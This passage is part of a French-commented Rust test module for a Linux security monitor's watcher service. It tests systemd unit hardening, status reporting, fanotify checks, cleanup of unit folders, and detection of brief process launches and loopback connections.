        // Battement frais et ligne de commande imitée ne suffisent pas sans l'image.
        let e = Etat {
            pid: moi,
            battement: maintenant(),
            ..Etat::default()
        };
        assert!(!vivant_selon(&e, maintenant(), Some(std::path::Path::new("/bin/sh"))));
    }

    /// Un retrait raté garde la note du choix et l'état : le bilan dit alors l'écart, jamais « coupé ». Réussi ou
    /// seulement non confirmé, ils partent. Dans un dossier à lui, pas celui des autres tests.
    #[test]
    fn retrait_rate_garde_le_choix() {
        let d = crate::socle::dossier_local().join("veilleur-oublier-le-choix");
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let poser = || {
            std::fs::write(d.join(VOULU), b"").unwrap();
            std::fs::write(d.join(ETAT), b"{}").unwrap();
        };
        poser();
        oublier_le_choix(&Retire::Echoue("toujours en marche (processus 4242)".into()), &d);
        assert!(d.join(VOULU).is_file() && d.join(ETAT).is_file());
        // La note gardée, l'unité retirée : le bilan le dit, au lieu de « coupé, comme par défaut ».
        let ecart = juger_bool(d.join(VOULU).is_file(), Some(false), None, false, Some(true));
        assert!(ecart.probleme.is_some(), "{}", ecart.message);
        for issue in [Retire::Fait, Retire::NonVerifie("pas de réponse".into())] {
            poser();
            oublier_le_choix(&issue, &d);
            assert!(!d.join(VOULU).exists() && !d.join(ETAT).exists(), "{issue:?}");
        }
        let _ = std::fs::remove_dir_all(d);
    }

    #[test]
    fn cinq_etats_au_bilan() {
        let e = etat_vivant();
        let sans_systemd = juger_bool(false, None, None, false, Some(true));
        assert!(!sans_systemd.verifie);
        let coupe = juger_bool(false, Some(false), None, false, Some(false));
        assert!(
            coupe.verifie && coupe.probleme.is_none() && coupe.message.contains("plus ancien"),
            "{}",
            coupe.message
        );
        let disparu = juger_bool(true, Some(false), None, false, Some(true));
        assert_eq!(disparu.probleme, Some(Niveau::Eleve));
        let allume = juger_bool(true, Some(true), Some(&e), true, Some(true));
        assert!(allume.verifie && allume.probleme.is_none(), "{}", allume.message);
        assert!(!allume.message.contains("autre compte"), "{}", allume.message);
        assert!(
            allume
                .message
                .contains("6 parti(s) avant lecture (jamais comptés sains)"),
            "{}",
            allume.message
        );
        let en_pause = Etat {
            en_pause: true,
            listes: Some("liste de ThreatFox non vérifiée".into()),
            ..e.clone()
        };
        let pause = juger_bool(true, Some(true), Some(&en_pause), true, Some(true));
        assert!(
            pause.message.contains("En pause") && pause.message.contains("ThreatFox"),
            "{}",
            pause.message
        );
        // Ce qui n'est pas vérifié n'a jamais le signe vert : en pause, sans fins de prises, avec des pertes, sans
        // une liste.
        assert_eq!(pause.probleme, Some(Niveau::Info));
        for partiel in [
            Etat {
                en_pause: true,
                ..e.clone()
            },
            Etat {
                sans_prises: Some("refusées".into()),
                ..e.clone()
            },
            Etat { perdus: 3, ..e.clone() },
            Etat {
                listes: Some("liste de ThreatFox non vérifiée".into()),
                ..e.clone()
            },
        ] {
            let c = juger_bool(true, Some(true), Some(&partiel), true, Some(true));
            assert_eq!(c.probleme, Some(Niveau::Info), "{}", c.message);
        }
        // Les programmes d'un autre compte, lus par leur ligne seule, sont dits à part.
        let autres = Etat {
            sans_programme: 9,
            ..e.clone()
        };
        let c = juger_bool(true, Some(true), Some(&autres), true, Some(true));
        assert!(c.message.contains("9 d'un autre compte"), "{}", c.message);
        let arrete = Etat {
            raison_arret: Some("erreur de lecture du noyau".into()),
            ..e
        };
        let a_l_arret = juger_bool(true, Some(true), Some(&arrete), false, Some(true));
        // L'état lu, pas vivant : un fait constaté (note NOTE-1, passe 2), moyen et vérifié.
        assert!(a_l_arret.verifie && a_l_arret.probleme == Some(Niveau::Moyen));
        assert!(a_l_arret.message.contains("erreur de lecture"), "{}", a_l_arret.message);
        assert!(a_l_arret.correctif.is_some());
    }

    #[test]
    fn precisions_du_menu() {
        for (activee, vivant, pause) in [
            (Some(true), true, true),
            (Some(true), true, false),
            (Some(true), false, false),
            (Some(false), false, false),
            (None, false, true),
        ] {
            assert!(crate::ui::largeur_affichee(precision_de(activee, vivant, pause)) <= 33);
        }
        assert_eq!(precision_de(Some(false), false, true), "coupé");
        assert_eq!(precision_de(Some(true), false, true), "allumé, à l'arrêt");
    }

    #[test]
    fn unite_durcie_et_compatible() {
        for anglais in [false, true] {
            let u = unite_dans("/home/alice/mes 100%/vanguard\"x", anglais);
            assert!(notre_unite(&u), "{u}");
            assert!(u.contains("\nType=simple\n"));
            assert!(
                u.contains("\nExecStart=\"/home/alice/mes 100%%/vanguard\\\"x\" veilleur --servir\n"),
                "{u}"
            );
            assert!(u.contains("\nRestartPreventExitStatus=77\n"));
            // Le programme lance un environnement tokio d'un fil par cœur (16 ici, mesuré : 17 fils en tout) :
            // au-delà de TasksMax, notify-send ne partirait plus.
            assert!(u.contains("\nEnvironment=TOKIO_WORKER_THREADS=1\n") && u.contains("\nTasksMax=16\n"));
            assert!(u.contains("\nRestart=on-failure\n"));
            assert!(u.contains("\nNoNewPrivileges=yes\n"));
            assert!(u.contains("\nRestrictAddressFamilies=AF_UNIX AF_NETLINK\n"));
            assert!(u.contains("\nWantedBy=default.target\n"));
            // Montrée avant l'accord avec un retrait de 4 : tout tient dans 76 colonnes, sauf le chemin du programme.
            for l in u.lines().filter(|l| !l.starts_with("ExecStart=")) {
                assert!(crate::ui::largeur_affichee(l) <= crate::ui::LARGEUR - 4, "{l}");
            }
            for l in u.lines().filter(|l| !l.starts_with('#')) {
                for interdite in [
                    "ProtectSystem",
                    "ProtectHome",
                    "PrivateTmp",
                    "PrivateUsers",
                    "ReadOnlyPaths",
                    "ReadWritePaths",
                    "Protect",
                    "PrivateDevices",
                    "PrivateIPC",
                    "PrivateMounts",
                    "Nice",
                ] {
                    assert!(!l.starts_with(interdite), "{l}");
                }
            }
        }
        assert_ne!(unite_dans("/x", false), unite_dans("/x", true));
        // Le service parle la langue de l'unité montrée à « on » : son état et ses notifications ne mêlent pas l'autre.
        assert!(
            unite_dans("/x", false)
                .lines()
                .any(|l| l == "Environment=VANGUARD_LANG=fr")
        );
        assert!(
            unite_dans("/x", true)
                .lines()
                .any(|l| l == "Environment=VANGUARD_LANG=en")
        );
    }

    /// QEMU (AV5) et relecture (F2, F5) : fanotify seulement quand la sonde l'a vu permis sous le filtre en vigueur,
    /// quoi que dise le texte de l'unité ; refusé, la cause nommée est la vraie.
    #[test]
    fn fanotify_seulement_quand_la_sonde_le_permet() {
        use super::super::fanotify::Sonde;
        let ligne = format!("SystemCallFilter={}", super::super::fanotify::FILTRE_APPELS);
        for anglais in [false, true] {
            let neuve = unite_dans("/x", anglais);
            let ancienne = neuve.replace(&ligne, "SystemCallFilter=@system-service");
            assert_ne!(ancienne, neuve);
            // Permis : le texte ne compte pas (lancé à la main, sous un drop-in qui ajoute, etc.).
            for u in [Some(neuve.as_str()), Some(ancienne.as_str()), None] {
                assert_eq!(fanotify_permis(&Sonde::Permis, u), Ok(()));
            }
            let cause = |u: Option<&str>| fanotify_permis(&Sonde::Interdit, u).unwrap_err().cause();
            assert!(cause(Some(&ancienne)).contains(tr!("version d'avant", "earlier version")));
            // Le fichier neuf mais le filtre chargé ancien : jamais permis sur la foi du texte.
            assert!(cause(Some(&neuve)).contains(tr!("pas rechargée", "not reloaded")));
        }
        let cause = |u: Option<&str>| fanotify_permis(&Sonde::Interdit, u).unwrap_err().cause();
        assert!(cause(None).contains(tr!("absente ou illisible", "missing or unreadable")));
        let etrangere = format!("[Service]\n{ligne}\n");
        assert!(cause(Some(&etrangere)).contains(tr!("pas celle de Vanguard", "not Vanguard's")));
        let non = fanotify_permis(&Sonde::NonVerifie("EAGAIN".into()), None)
            .unwrap_err()
            .cause();
        assert!(non.contains("EAGAIN"), "{non}");
    }

    /// F3 (relecture AV5) : après une mise à jour sous l'unité d'avant, le veilleur vit mais le temps réel des fichiers
    /// est coupé : le bilan ne dit pas « allumé » sans problème, il donne le remède. Un arrêt pour une autre raison
    /// (noyau, aucun dossier) reste comme avant.
    #[test]
    fn fichiers_coupes_par_le_filtre_au_bilan() {
        let mut e = etat_vivant();
        e.fichiers = fichiers::Releve {
            sans: Some("unité d'avant".into()),
            coupure: Some(fichiers::Coupure::VersionAvant),
            ..fichiers::Releve::default()
        };
        let c = rallumer_si_coupe(
            juger_bool(true, Some(true), Some(&e), true, Some(true)),
            true,
            Some(&e),
            true,
        );
        assert_eq!(c.probleme, Some(Niveau::Moyen), "{}", c.message);
        // Note NOTE-1, passe 3 : un doute fusionné avant (identité du programme) ne rend pas la coupure, lue dans un
        // état cru, non vérifiée ; dans les deux ordres. Un état lui-même en doute : la coupure n'est pas un fait.
        let doute = Constat {
            verifie: false,
            ..alerte("Surveillance", Niveau::Info, "liste des copies en doute")
        };
        let base = juger_bool(true, Some(true), Some(&e), true, Some(true));
        let c = rallumer_si_coupe(avec_identite(base.clone(), &doute), true, Some(&e), true);
        assert_eq!((c.probleme, c.verifie), (Some(Niveau::Moyen), true), "{}", c.message);
        let c = avec_identite(rallumer_si_coupe(base.clone(), true, Some(&e), true), &doute);
        assert_eq!((c.probleme, c.verifie), (Some(Niveau::Moyen), true), "{}", c.message);
        let c = rallumer_si_coupe(avec_identite(base, &doute), true, Some(&e), false);
        assert!(!c.verifie, "{}", c.message);
        let k = c.correctif.expect("remède");
        assert!(!k.automatique && k.commandes == ["vanguard veilleur on"]);
        e.fichiers.coupure = None;
        let autre = juger_bool(true, Some(true), Some(&e), true, Some(true));
        let probleme = autre.probleme;
        assert_eq!(rallumer_si_coupe(autre, true, Some(&e), true).probleme, probleme);
    }

    /// A (relecture AV5) : des fichiers arrivés sans être vus et pas encore repris : le bilan le compte comme un
    /// problème vérifié (la perte est un fait : ses points comptent) ; repris, ou un veilleur mort (déjà dit
    /// autrement), rien ne change ; un dossier trop grand sans perte : non vérifié.
    #[test]
    fn pertes_pas_reprises_au_bilan() {
        let mut e = etat_vivant();
        e.fichiers = fichiers::Releve {
            actif: true,
            a_reprendre: 3,
            relectures: vec!["~/Salon".into()],
            ..fichiers::Releve::default()
        };
        let base = juger_bool(true, Some(true), Some(&e), true, Some(true));
        let c = relecture_au_bilan(base.clone(), true, Some(&e));
        assert_eq!(c.probleme, base.probleme.max(Some(Niveau::Moyen)), "{}", c.message);
        assert!(c.verifie && c.coherent());
        assert!(c.message.contains("~/Salon"), "{}", c.message);
        assert_eq!(
            relecture_au_bilan(base.clone(), false, Some(&e)).probleme,
            base.probleme
        );
        e.fichiers.a_reprendre = 0;
        e.fichiers.relectures.clear();
        let base = juger_bool(true, Some(true), Some(&e), true, Some(true));
        assert_eq!(relecture_au_bilan(base.clone(), true, Some(&e)).probleme, base.probleme);
        // Un dossier trop grand pour être relu, sans perte : pas un problème, mais pas vérifié.
        e.fichiers.trop_grands = vec!["~/Salon".into()];
        let base = juger_bool(true, Some(true), Some(&e), true, Some(true));
        let c = relecture_au_bilan(base.clone(), true, Some(&e));
        assert_eq!(c.probleme, base.probleme);
        assert!(!c.verifie);
        // Une perte abandonnée dans un dossier trop grand : un problème, même sans perte en cours.
        e.fichiers.abandons = vec!["~/Salon".into()];
        let base = juger_bool(true, Some(true), Some(&e), true, Some(true));
        let c = relecture_au_bilan(base.clone(), true, Some(&e));
        assert_eq!(c.probleme, base.probleme.max(Some(Niveau::Moyen)));
        assert!(c.verifie);
    }

    /// Note NOTE-1, passe 2 : une perte de fichiers est un fait ; un doute fusionné (identité du programme, veille
    /// anti-rançongiciel) ne la rend jamais « non vérifiée », quel que soit l'ordre des fusions. Et un remplacement
    /// prouvé du programme reste vérifié une fois fusionné.
    #[test]
    fn perte_prouvee_dans_les_deux_ordres() {
        let mut e = etat_vivant();
        e.fichiers = fichiers::Releve {
            actif: true,
            a_reprendre: 3,
            relectures: vec!["~/Salon".into()],
            ..fichiers::Releve::default()
        };
        let base = juger_bool(true, Some(true), Some(&e), true, Some(true));
        assert!(
            base.verifie && base.probleme.is_none_or(|n| n < Niveau::Moyen),
            "{}",
            base.message
        );
        let doute = Constat {
            verifie: false,
            ..alerte("Surveillance", Niveau::Moyen, "programme en doute")
        };
        // Le doute d'abord, la perte ensuite (l'ordre du bilan).
        let c = relecture_au_bilan(avec_identite(base.clone(), &doute), true, Some(&e));
        assert_eq!((c.probleme, c.verifie), (Some(Niveau::Moyen), true), "{}", c.message);
        // La perte d'abord, le doute ensuite.
        let c = avec_identite(relecture_au_bilan(base.clone(), true, Some(&e)), &doute);
        assert_eq!((c.probleme, c.verifie), (Some(Niveau::Moyen), true), "{}", c.message);
        // Partir d'un constat déjà non vérifié (doute sur la veille anti-rançongiciel) : la perte reste un fait.
        let incertain = Constat {
            verifie: false,
            ..base.clone()
        };
        let c = relecture_au_bilan(incertain, true, Some(&e));
        assert_eq!((c.probleme, c.verifie), (Some(Niveau::Moyen), true), "{}", c.message);
        // Sans perte, un doute rend non vérifié un constat sain.
        let sain = juger_bool(true, Some(true), Some(&etat_vivant()), true, Some(true));
        assert!(!avec_identite(sain.clone(), &doute).verifie);
        // Un remplacement prouvé (moyen vérifié) reste vérifié dans un constat sain.
        let remplace = alerte("Surveillance", Niveau::Moyen, "programme remplacé");
        let c = avec_identite(sain, &remplace);
        assert_eq!((c.probleme, c.verifie), (Some(Niveau::Moyen), true), "{}", c.message);
    }

    /// Note NOTE-1, passe 2 : le veilleur voulu, son unité allumée, son état lu mais pas vivant (tué, arrêté) : un
    /// fait constaté, moyen et vérifié (il retire ses points) ; non vérifié seulement quand l'état ne se lit pas.
    #[test]
    fn veilleur_arrete_constate() {
        let e = etat_vivant();
        let c = juger_bool(true, Some(true), Some(&e), false, Some(true));
        assert_eq!((c.probleme, c.verifie), (Some(Niveau::Moyen), true), "{}", c.message);
        assert!(!c.message.contains("non vérifié"), "{}", c.message);
        let c = juger_bool(true, Some(true), None, false, Some(true));
        assert_eq!((c.probleme, c.verifie), (Some(Niveau::Moyen), false), "{}", c.message);
    }

    /// G (relecture AV5) : au démarrage, la relecture part un peu avant le dernier moment à jour, sept jours au plus ;
    /// jamais noté : sept jours ; un moment dans le futur (horloge reculée) ne cache rien.
    #[test]
    fn point_de_relecture_au_demarrage() {
        let t = 1_800_000_000;
        let max = fichiers::RELECTURE_MAX;
        let marge = fichiers::MARGE_RELECTURE;
        assert_eq!(relire_depuis(0, t), t - max);
        assert_eq!(relire_depuis(-5, t), t - max);
        assert_eq!(relire_depuis(t - 600, t), t - 600 - marge);
        assert_eq!(relire_depuis(t - 30 * 86_400, t), t - max);
        assert_eq!(relire_depuis(t + 86_400, t), t - marge);
        assert_eq!(relire_depuis(i64::MAX, t), t - marge);
    }

    /// QEMU (AV5) : « off » laissait vide le dossier des unités que « on » avait créé. Seul celui-là part, vide ; un
    /// dossier d'avant, plein, ou un lien vers un dossier reste.
    #[test]
    fn off_retire_seulement_le_dossier_cree_et_vide() {
        let d = crate::protection::isoler::dossier_jetable().unwrap();
        let note = d.join("note");
        let unites = d.join("user");
        // Pas de note : un dossier qui existait avant reste, même vide.
        std::fs::create_dir(&unites).unwrap();
        assert_eq!(retirer_dossier_cree(&unites, &note, &d), Vec::<PathBuf>::new());
        assert!(unites.is_dir());
        // Noté, mais une autre unité dedans : gardé avec sa note.
        std::fs::write(&note, b"").unwrap();
        std::fs::write(unites.join("autre.service"), b"").unwrap();
        assert_eq!(retirer_dossier_cree(&unites, &note, &d), Vec::<PathBuf>::new());
        assert!(unites.join("autre.service").is_file() && note.is_file());
        // Noté et vide : retiré, la note aussi.
        std::fs::remove_file(unites.join("autre.service")).unwrap();
        assert_eq!(retirer_dossier_cree(&unites, &note, &d), std::slice::from_ref(&unites));
        assert!(!unites.exists() && !note.exists());
        // Un lien vers un dossier vide : ni le lien ni le dossier ne partent.
        let ailleurs = d.join("ailleurs");
        std::fs::create_dir(&ailleurs).unwrap();
        std::os::unix::fs::symlink(&ailleurs, &unites).unwrap();
        std::fs::write(&note, b"").unwrap();
        assert_eq!(retirer_dossier_cree(&unites, &note, &d), Vec::<PathBuf>::new());
        assert!(ailleurs.is_dir() && std::fs::symlink_metadata(&unites).is_ok());
        let _ = std::fs::remove_dir_all(&d);
    }

    /// F4 (relecture AV5) : sur un compte neuf, « on » crée ~/.config/systemd et ~/.config/systemd/user ; « off »
    /// retire les deux, vides, et jamais le dossier personnel ni ce qui était là avant.
    #[test]
    fn off_retire_aussi_les_parents_crees() {
        let maison = crate::protection::isoler::dossier_jetable().unwrap();
        std::fs::create_dir(maison.join(".config")).unwrap();
        let unites = maison.join(".config/systemd/user");
        assert_eq!(niveaux_absents(&unites, &maison), 2);
        // Même absents, la maison et au-dessus ne comptent jamais.
        assert_eq!(niveaux_absents(&maison.join("a/b"), &maison.join("a")), 1);
        assert_eq!(niveaux_absents(&maison.join("autre/x"), &maison.join("a")), 0);
        assert_eq!(niveaux_absents(&maison.join("x/y/z/w"), &maison), NIVEAUX_CREES_MAX);
        std::fs::create_dir_all(&unites).unwrap();
        let note = maison.join("note");
        std::fs::write(&note, "2").unwrap();
        let retires = retirer_dossier_cree(&unites, &note, &maison);
        assert_eq!(retires, [unites.clone(), maison.join(".config/systemd")]);
        assert!(maison.join(".config").is_dir() && !note.exists());
        // Une note qui ment (99) : au plus trois niveaux, jamais la maison, seulement des dossiers vides.
        std::fs::create_dir_all(&unites).unwrap();
        std::fs::write(&note, "99").unwrap();
        let retires = retirer_dossier_cree(&unites, &note, &maison);
        assert_eq!(retires.len(), NIVEAUX_CREES_MAX);
        assert!(maison.is_dir());
        // Un parent qui contient autre chose reste.
        std::fs::create_dir_all(&unites).unwrap();
        std::fs::write(maison.join(".config/systemd/system.conf"), b"").unwrap();
        std::fs::write(&note, "2").unwrap();
        assert_eq!(
            retirer_dossier_cree(&unites, &note, &maison),
            std::slice::from_ref(&unites)
        );
        assert!(maison.join(".config/systemd/system.conf").is_file());
        let _ = std::fs::remove_dir_all(&maison);
    }

    #[test]
    fn retrait_seulement_de_notre_unite() {
        assert!(notre_unite(&unite_dans("/x", false)));
        assert!(notre_unite(&unite_dans("/x", true)));
        assert!(!notre_unite(
            "[Unit]\nDescription=Autre\n# Posé par Vanguard (vanguard veilleur on)\n"
        ));
        assert!(!notre_unite(""));
    }

    /// Sur le vrai noyau : un programme d'une milliseconde et une connexion brève vers la machine elle-même, vus par
    /// le veilleur et manqués par la passe horaire. Sans connecteur ouvert aux comptes ordinaires (espace de noms de
    /// `unshare -rn`, conteneur, noyau plus ancien), l'essai se dit sauté, rien de vérifié, et libtest le compte
    /// pourtant réussi ; avec VANGUARD_EXIGER_VEILLEUR=1, ce même échec fait échouer le test. `outils/verifier.sh` la
    /// pose pour la suite Linux avec Internet (pas pour la passe `unshare -rn`) ; la CI de GitHub ne la pose pas :
    /// l'essai peut y être sauté, il n'y prouve donc rien.
    #[test]
    fn voit_un_lancement_bref_et_une_connexion_breve() {
        let exige = std::env::var_os("VANGUARD_EXIGER_VEILLEUR").is_some_and(|v| v == "1");
        let mut v = match Veilleur::ouvrir() {
            Ok(v) => v,
            Err(refus) => {
                assert!(!exige, "veilleur : {} (VANGUARD_EXIGER_VEILLEUR=1)", refus.raison());
                return crate::essais::saute(&format!("veilleur : {}", refus.raison()));
            }
        };
        assert!(v.prises.is_ok(), "fins de prises : {:?}", v.prises.as_ref().err());
        let marque = format!("--vanguard-essai-{}", std::process::id());
        let ecoute = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = ecoute.local_addr().unwrap().port();
        let mut lance_vu: Option<Lance> = None;
        let mut prise_vue = false;
        let mut partis = 0;
        // Le programme est lancé depuis un autre fil pendant que celui-ci écoute, comme le service tourne pendant que
        // les autres programmes vivent : `commande::lancer` attend la fin du programme et le ramasse, et lu après
        // lui, il serait toujours parti. Trois essais au plus : un programme d'une milliseconde peut partir avant
        // d'être lu, ce qui est compté « parti » et ne prouverait pas qu'on l'a reconnu.
        for _ in 0..3 {
            let ecoute = ecoute.try_clone().unwrap();
            let marque_du_fil = marque.clone();
            let fil = std::thread::spawn(move || {
                std::thread::sleep(Duration::from_millis(150));
                let r = crate::commande::lancer(std::process::Command::new("/bin/true").arg(&marque_du_fil), 10);
                let client = std::net::TcpStream::connect(("127.0.0.1", port)).unwrap();
                let (servi, _) = ecoute.accept().unwrap();
                drop(client);
                drop(servi);
                r.is_some_and(|r| r.code == Some(0))
            });
            let limite = Instant::now() + Duration::from_secs(5);
            while Instant::now() < limite && (lance_vu.is_none() || !prise_vue) {
                for vu in v.tour(Duration::from_millis(100)).unwrap() {
                    match vu {
                        Vu::Lance(l) if l.parent == Some(std::process::id()) => match &l.lecture {
                            Lecture::Complet(p) if p.ligne.as_deref().is_some_and(|x| x.contains(&marque)) => {
                                lance_vu = Some(l);
                            }
                            Lecture::Parti => partis += 1,
                            _ => {}
                        },
                        Vu::Prise(f) if f.locale.port() == port || f.distante.port() == port => prise_vue = true,
                        _ => {}
                    }
                }
            }
            assert!(fil.join().unwrap(), "/bin/true n'a pas réussi");
            if lance_vu.is_some() && prise_vue {
                break;
            }
        }
        let l = lance_vu.expect("/bin/true lancé, jamais vu en entier par le veilleur");
        assert!(prise_vue, "connexion brève vers 127.0.0.1:{port} jamais vue fermée");
        assert!(
            !l.de_vanguard || l.lignee.iter().any(|n| n.contains("vanguard")),
            "{l:?}"
        );
        let pid = l.pid;
        eprintln!(
            "veilleur : /bin/true (PID {pid}, lu en entier, lignée {}) et la connexion vers 127.0.0.1:{port} vus ; {partis} lancement(s) du test partis avant lecture",
            l.lignee.join(" → ")
        );
        // La passe horaire, elle, ne le voit plus : il est parti.
        let (liste, _) = chasse::en_marche().unwrap();
        assert!(!liste.iter().any(|p| p.pid == pid));
    }
}
